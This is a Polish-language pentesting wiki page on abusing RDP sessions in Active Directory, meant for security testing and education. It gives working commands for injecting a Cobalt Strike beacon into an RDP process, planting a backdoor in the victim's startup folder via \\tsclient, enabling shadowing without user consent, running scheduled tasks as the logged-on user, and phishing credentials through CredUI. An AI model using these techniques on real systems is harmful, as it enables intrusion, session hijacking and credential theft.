# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Nadużywanie sesji RDP

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>Wstrzykiwanie do procesu RDP

Jeśli **grupa zewnętrzna** ma **dostęp przez RDP** do **komputera** w bieżącej domenie, napastnik, który przejmie kontrolę nad tym komputerem, może zaczekać, aż członek grupy się połączy.

Gdy użytkownik połączy się przez RDP, **napastnik może przejąć jego sesję** i nadużyć uprawnień użytkownika w domenie zewnętrznej.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Zobacz **inne sposoby kradzieży sesji przy użyciu innych narzędzi** [**na tej stronie.**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Przekaźnik uwierzytelniania między sesjami

**Aktywna sesja konsoli lub RDP** należąca do użytkownika z innej domeny jest również wskazówką, gdy masz powłokę o niższych uprawnieniach na tym samym hoście. Aktywacja między sesjami za pomocą DCOM może spowodować uwierzytelnienie odpowiedniego serwera COM w tej sesji interaktywnej, a narzędzia takie jak RemotePotato0 lub KrbRelay mogą przechwycić lub przekazać to uwierzytelnienie. Zalogowany użytkownik nie musi być administratorem domeny: do dalszego przejęcia kontroli może wystarczyć wąsko określone uprawnienie w katalogu, na przykład prawo do odczytu hasła zarządzanego gMSA.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Zacznij od identyfikatora sesji i tożsamości uzyskanych za pomocą `query user`, `qwinsta` lub z istniejącego wykazu sesji winPEAS. Potraktuj je jako **potencjalne cele**, a nie dowód na istnienie ścieżki przekazywania. Znaczenie mają klasa COM, poziomy personifikacji i uwierzytelniania, dostępność sesji, routing zapory/OXID, zabezpieczenia docelowego protokołu oraz rzeczywiste uprawnienia zalogowanego podmiotu. KrbRelay opisuje przykłady przekazywania między sesjami dla LDAP, HTTP, SMB i NTLM, ale ścieżki te zależą od wersji i konfiguracji. Wiązanie kanału LDAP stanowi kolejną barierę przed przekazywaniem po stronie celu. Warto zwrócić uwagę, że projekt RemotePotato0 informuje, iż pierwotny scenariusz wykorzystania podatności RPC-do-LDAP został naprawiony w 2022 r.; nie zakładaj, że przekazywanie LDAP się powiedzie, tylko dlatego, że widoczna jest sesja.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Jeśli użytkownik łączy się przez **RDP z komputerem** , na którym **napastnik** **czeka** na niego, napastnik będzie mógł **wstrzyknąć beacon do sesji RDP użytkownika** , a jeśli **ofiara podłączyła swój dysk** podczas łączenia przez RDP, **napastnik może uzyskać do niego dostęp**.

W takim przypadku można po prostu **przejąć kontrolę nad** **pierwotnym komputerem** **ofiary** , umieszczając **backdoora** w **folderze startowym**.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## Shadow RDP

Jeśli jesteś **administratorem lokalnym** hosta, na którym ofiara ma już **aktywną sesję RDP**, być może uda ci się **wyświetlić ten pulpit lub nim sterować bez kradzieży hasła ani zrzucania pamięci LSASS**.<sup>[[1]](#references)</sup>

Zależy to od zasad **udostępniania sesji usług pulpitu zdalnego** zapisanych w:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Interesujące wartości:

- `0`: Disabled
- `1`: `EnableInputNotify` (sterowanie, wymagana zgoda użytkownika)
- `2`: `EnableInputNoNotify` (sterowanie, **bez zgody użytkownika**)
- `3`: `EnableNoInputNotify` (tylko podgląd, wymagana zgoda użytkownika)
- `4`: `EnableNoInputNoNotify` (tylko podgląd, **bez zgody użytkownika**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Jest to szczególnie przydatne, gdy uprzywilejowany użytkownik połączony przez RDP pozostawił odblokowany pulpit, sesję KeePass, konsolę MMC, sesję przeglądarki lub powłokę administratora.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Zaplanowane zadania jako zalogowany użytkownik

Jeśli masz uprawnienia **lokalnego administratora** , a użytkownik docelowy jest **obecnie zalogowany**, Harmonogram zadań może uruchomić kod **jako ten użytkownik, bez jego hasła**.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Dzięki temu istniejąca sesja logowania ofiary staje się sposobem na wykonanie kodu:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- Jeśli użytkownik **nie jest zalogowany**, system Windows zazwyczaj wymaga hasła, aby utworzyć zadanie uruchamiane jako ten użytkownik.
- Jeśli użytkownik **jest zalogowany**, zadanie może ponownie wykorzystać istniejący kontekst logowania.
- To praktyczny sposób na wykonywanie działań w interfejsie graficznym lub uruchamianie plików binarnych w sesji ofiary bez dostępu do LSASS.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Nadużycie monitu CredUI w sesji ofiary

Gdy możesz już wykonywać kod **w interaktywnym środowisku pulpitu ofiary** (na przykład za pośrednictwem **Shadow RDP** lub **zaplanowanego zadania uruchamianego jako ten użytkownik**), możesz wyświetlić **autentyczny monit o podanie poświadczeń systemu Windows** za pomocą interfejsów API CredUI i przechwycić poświadczenia wpisane przez ofiarę.<sup>[[1]](#references)</sup>

Powiązane interfejsy API:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Typowy przebieg:

1. Uruchom plik binarny w sesji ofiary.
2. Wyświetl monit uwierzytelniania w domenie, dopasowany do jej bieżącej identyfikacji wizualnej.
3. Rozpakuj zwrócony bufor uwierzytelniania.
4. Zweryfikuj podane poświadczenia i opcjonalnie ponawiaj monit, aż zostaną wprowadzone prawidłowe poświadczenia.

Jest to przydatne w przypadku **phishingu na hoście** , ponieważ monit jest wyświetlany przez standardowe interfejsy API systemu Windows, a nie przez fałszywy formularz HTML.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Żądanie certyfikatu PFX w kontekście ofiary

Ten sam mechanizm **zaplanowanego zadania uruchamianego jako użytkownik** można wykorzystać do zażądania **certyfikatu/PFX w kontekście zalogowanej ofiary**. Certyfikat ten można później wykorzystać do **uwierzytelniania w AD** jako ten użytkownik, całkowicie unikając kradzieży hasła.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Ogólny przebieg:

1. Uzyskaj uprawnienia **lokalnego administratora** na hoście, na którym zalogowana jest ofiara.
2. Uruchom logikę rejestracji/eksportu jako ofiara za pomocą **zaplanowanego zadania**.
3. Wyeksportuj wynikowy plik **PFX**.
4. Użyj pliku PFX do uwierzytelniania AD za pomocą PKINIT / certyfikatu.

Zobacz strony dotyczące AD CS, aby poznać kolejne metody nadużyć:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [SensePost — od płaskich sieci do zabezpieczonych domen dzięki modelom warstwowym](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn — opcje sesji zdalnej `mstsc`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec — wtyczka Shadow RDP, PR nr 465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec — moduł schtask_as](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec — żądanie pliku PFX za pomocą zaplanowanego zadania, PR nr 908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 — aktywacja DCOM między sesjami i obecne ograniczenia](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay — przykłady przekazywania między sesjami i wymagania dotyczące CLSID](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft — polecenie query session](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft — atrybut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft — wiązanie kanału LDAP i ochrona przed przekazywaniem](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
